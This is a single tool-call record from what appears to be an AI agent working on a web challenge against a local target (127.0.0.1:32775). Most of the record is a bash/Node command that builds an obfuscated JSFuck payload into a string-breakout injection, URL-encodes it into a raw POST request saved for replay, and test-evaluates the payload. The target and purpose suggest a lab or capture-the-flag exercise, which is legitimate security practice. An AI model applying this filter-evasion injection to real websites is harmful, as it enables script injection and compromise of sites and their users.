# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"把 JSFuck payload 拼进完整 POST 请求报文并 URL 编码，保存为 packet-file 供重放","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/jsf \u0026\u0026 node -e \"const fs=require('fs');const p=fs.readFileSync('/tmp/jsf/payload.txt','utf8');const v='\\\";'+p+'//';const body='name='+encodeURIComponent(v);const req='POST /page HTTP/1.1\\r\\nHost: 127.0.0.1:32775\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: '+body.length+'\\r\\n\\r\\n'+body;fs.writeFileSync('/tmp/jsf/req.http',req);console.log('bodylen',body.length);\" \u0026\u0026 node -e \"const fs=require('fs');const s=fs.readFileSync('/tmp/jsf/req.http','utf8');const b=s.split('\\r\\n\\r\\n')[1];const v=decodeURIComponent(b.slice(5));const p=v.slice(2,-2);const jsfuck=require('/tmp/jsf/node_modules/jsfuck');\" 2\u003e/dev/null; node -e \"const fs=require('fs');const vm=require('vm');const s=fs.readFileSync('/tmp/jsf/req.http','utf8');const b=s.split('\\r\\n\\r\\n')[1];const v=decodeURIComponent(b.slice(5));const p=v.slice(2,-2);const r=vm.runInNewContext(p);console.log('decoded eval ok, result=',r);\"","timeout":60},"identifier":"build_packet_file"}
```

